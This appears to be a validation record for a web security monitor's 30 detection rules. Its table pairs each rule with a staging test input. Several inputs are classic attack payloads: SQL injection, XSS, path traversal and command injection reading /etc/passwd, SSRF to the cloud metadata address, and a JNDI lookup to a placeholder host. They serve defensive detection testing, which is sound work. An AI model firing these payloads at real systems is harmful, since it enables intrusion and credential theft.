# Detection validation

M5 acceptance (SPEC §15): at least 25 of the 30 rules triggered on staging copies of the owner's sites, recorded here. The staging run needs the Cloudflare account and the two sites connected (Gate A, SPEC §14 step 4), so it is an owner item. Until then, this records the local evidence: every rule below fires on its positive fixtures and stays silent on its negatives in `packages/detections` (255+ tests), and the signed-batch path (ingest → site monitor → incident) is exercised end to end in `apps/ingest` and E2E.

## How to run the staging validation

1. On each site's staging copy, connect the edge connector (block mode off) or the Node SDK, with `ENVIRONMENT=staging`.
2. From a machine you control, replay the scenarios in the "Staging scenario" column. Use only your own staging hosts; never point them at production or anyone else's site.
3. After each scenario, open Incidents and record the incident title and time in the table. Mark a rule ✓ when an incident with that rule appears within two minutes.
4. Mark any false positives seen during the two-week review in the last column.

## Rules

| Rule                                        | Kind      | Local fixtures                       | Staging scenario                                                  | Staging result | False positives |
| ------------------------------------------- | --------- | ------------------------------------ | ----------------------------------------------------------------- | -------------- | --------------- |
| AUTH-001 Brute force on one account         | threshold | ✓ fires at 10 failures, 9 stay quiet | 10 wrong passwords for one test account                           |                |                 |
| AUTH-002 Credential stuffing                | threshold | ✓ many accounts from one address     | 20 logins, 20 accounts, one address                               |                |                 |
| AUTH-003 Password spraying                  | threshold | ✓ many accounts, several addresses   | 3 tries each for 15 accounts from 3 addresses                     |                |                 |
| AUTH-004 Login success after failures       | sequence  | ✓ critical after 5 failures          | 5 failures then the right password                                |                |                 |
| AUTH-005 Login from a new country           | sequence  | ✓ after a baseline only              | sign in through a VPN in a new country                            |                |                 |
| AUTH-006 Impossible travel                  | sequence  | ✓ far apart, neighbours fine         | two countries 5,000 km apart within an hour                       |                |                 |
| AUTH-007 Login from a risky network         | signature | ✓ hosting and Tor                    | sign in through a cloud VM                                        |                |                 |
| AUTH-008 MFA fatigue                        | threshold | ✓                                    | 6 rejected MFA prompts in 10 minutes                              |                |                 |
| AUTH-009 Account given admin rights         | signature | ✓                                    | promote a test user to admin                                      |                |                 |
| WEB-001 SQL injection attempt               | signature | ✓ 9 positives, 9 negatives           | `?id=1' OR '1'='1`                                                |                |                 |
| WEB-002 Cross-site scripting attempt        | signature | ✓                                    | `?q=<script>alert(1)</script>`                                    |                |                 |
| WEB-003 Path traversal / file inclusion     | signature | ✓                                    | `/download?file=../../etc/passwd`                                 |                |                 |
| WEB-004 Command injection attempt           | signature | ✓                                    | `?host=127.0.0.1;cat /etc/passwd`                                 |                |                 |
| WEB-005 Server-side request forgery attempt | signature | ✓                                    | `?url=http://169.254.169.254/latest/meta-data/`                   |                |                 |
| WEB-006 Template / JNDI injection           | signature | ✓                                    | user agent `${jndi:ldap://x.example/a}`                           |                |                 |
| WEB-007 Sensitive file probe                | signature | ✓                                    | `GET /.env`                                                       |                |                 |
| WEB-008 Admin panel discovery               | threshold | ✓ 5 different admin paths            | `/wp-admin`, `/admin`, `/administrator`, `/phpmyadmin`, `/cpanel` |                |                 |
| WEB-009 Known attack tool                   | signature | ✓                                    | user agent `sqlmap/1.8`                                           |                |                 |
| WEB-010 Directory brute force               | threshold | ✓ 50 not-founds                      | 60 random paths in a minute                                       |                |                 |
| WEB-011 Known exploit attempt               | signature | ✓                                    | a published CVE probe path from the catalogue                     |                |                 |
| WEB-012 XML-RPC abuse                       | threshold | ✓ POSTs only                         | 30 POSTs to `/xmlrpc.php`                                         |                |                 |
| WEB-013 Unusual HTTP method                 | signature | ✓                                    | `TRACE /`                                                         |                |                 |
| WEB-014 Possible web shell                  | signature | ✓                                    | `GET /uploads/shell.php?cmd=id`                                   |                |                 |
| RATE-001 Request flood                      | threshold | ✓ 300 a minute                       | 400 requests in a minute (staging only)                           |                |                 |
| RATE-002 Traffic anomaly                    | anomaly   | ✓ 5× the hour's median               | needs a week of baseline; replay a burst after it                 |                |                 |
| RATE-003 Error spike                        | threshold | ✓ volume and share                   | 100 requests to a path that returns 500                           |                |                 |
| BOT-001 Aggressive scraper                  | threshold | ✓ never people                       | 200 page fetches from one bot user agent                          |                |                 |
| BOT-002 Fake search-engine bot              | signature | ✓                                    | Googlebot user agent from a non-Google address                    |                |                 |
| ADMIN-001 Plugin or theme change            | signature | ✓                                    | install a plugin on the staging WordPress                         |                |                 |
| INT-001 Known malicious source              | modifier  | ✓ reputation ≥ 70                    | an address seen attacking three times this week                   |                |                 |

Local: 30 of 30. Staging: pending (owner item, needs Gate A).
